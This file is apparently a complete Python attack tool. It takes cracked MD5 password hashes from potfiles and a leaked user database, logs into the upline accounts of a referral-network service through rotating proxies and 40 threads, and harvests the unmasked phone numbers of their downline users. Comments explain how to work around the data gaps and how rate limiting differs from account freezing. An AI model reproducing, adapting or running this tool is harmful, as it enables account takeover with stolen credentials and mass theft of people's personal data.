#!/usr/bin/env python3
"""从「仍掩码的行」反推上级 → 登录 → sing_user_list 拉明文。

用法:
  python3 mask_upline_harvest.py --csv out/users_FINAL.csv --master master_phones_byid.json \
      --pots '*.pot' --base https://api.example --out team_mask.jsonl --done team_mask_done.txt

为什么不用 dump 里的团队人数筛：原始 dump 的 share_id 字段大量残缺，
真正有下线的上级在那里数出来是 0，会被 `> 0` 直接丢掉。从缺口行反推才是对的。
"""
import argparse, csv, glob, json, os, random, threading, time
import concurrent.futures as cf
import requests

UA = 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/120 Mobile Safari/537.36'


def load_pots(patterns):
    pots = {}
    for pat in patterns:
        for fn in glob.glob(pat):
            for l in open(fn, errors='ignore'):
                l = l.strip()
                if ':' in l:
                    h, pw = l.split(':', 1)
                    pots.setdefault(h.lower(), pw)
    return pots


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--csv', required=True, help='最新名册 CSV')
    ap.add_argument('--master', required=True, help='id -> {phone,password,...} 的 master json')
    ap.add_argument('--pots', nargs='*', default=['*.pot'])
    ap.add_argument('--base', required=True)
    ap.add_argument('--out', default='team_mask.jsonl')
    ap.add_argument('--done', default='team_mask_done.txt')
    ap.add_argument('--mask-status', default='掩码', help="CSV 里标记掩码的状态值")
    ap.add_argument('--threads', type=int, default=40)
    ap.add_argument('--proxy-file', default='')
    a = ap.parse_args()

    pots = load_pots(a.pots)
    master = json.load(open(a.master))
    rows = {r['ID']: r for r in csv.DictReader(open(a.csv, encoding='utf-8-sig'))}

    want = set()
    for r in rows.values():
        if r.get('手机号状态') != a.mask_status:
            continue
        for k in ('上级ID', '二级上级ID', '三级上级ID'):
            v = (r.get(k) or '').strip()
            if v and v != '0':
                want.add(v)
            else:
                break

    done = set(x.strip() for x in open(a.done)) if os.path.exists(a.done) else set()
    tasks = []
    for uid in want - done:
        r = rows.get(uid)
        if not r or r.get('手机号状态') != '明文' or not str(r.get('手机号', '')).isdigit():
            continue
        md5 = str((master.get(uid) or {}).get('password') or '').lower()
        if md5 in pots:
            tasks.append((uid, r['手机号'], pots[md5]))

    print('目标上级 %d | 可登录 %d' % (len(want), len(tasks)), flush=True)
    proxies = [l.strip() for l in open(a.proxy_file) if l.strip()] if a.proxy_file else []
    lock = threading.Lock()
    cnt = {'ok': 0, 'subs': 0}
    t0 = time.time()
    out = open(a.out, 'a', encoding='utf-8')

    def one(t):
        uid, ph, pw = t
        H = {'User-Agent': UA, 'Content-Type': 'application/json',
             'Origin': a.base, 'Referer': a.base + '/'}
        s = requests.Session()          # keep-alive 是吞吐的全部，别用裸 requests
        s.verify = True
        if proxies:
            px = random.choice(proxies)
            s.proxies = {'http': px, 'https': px}
        try:
            j = s.post(a.base + '/api/index/login', json={'phone': ph, 'password': pw}, headers=H, timeout=10)
            d = json.loads(j.content.decode('utf-8-sig', 'ignore'))
        except Exception:
            return
        if d.get('code') != 1:
            # 访问太过频繁 = 限流（回队列）；您的账号当前存在风险 = 冻结（别重试）
            return
        tok = (d.get('data') or {}).get('token')
        try:
            rr = s.post(a.base + '/api/user/sing_user_list', json={'token': tok}, headers=H, timeout=60)
            j2 = json.loads(rr.content.decode('utf-8-sig', 'ignore'))
            lst = ((j2.get('data') or {}).get('list')) or []
        except Exception:
            lst = []
        with lock:
            cnt['ok'] += 1
            if lst:
                out.write(json.dumps({'target': uid, 'phone': ph, 'sub': lst}, ensure_ascii=False) + '\n')
                out.flush()
                cnt['subs'] += len(lst)
            open(a.done, 'a').write(uid + '\n')
            if cnt['ok'] % 20 == 0:
                print('[%d] subs=%d %.1f/s' % (cnt['ok'], cnt['subs'], cnt['ok'] / (time.time() - t0)), flush=True)

    with cf.ThreadPoolExecutor(a.threads) as ex:
        list(ex.map(one, tasks))
    out.close()
    print('[DONE] %d 账号, subs=%d, %.0fs' % (cnt['ok'], cnt['subs'], time.time() - t0), flush=True)


if __name__ == '__main__':
    main()
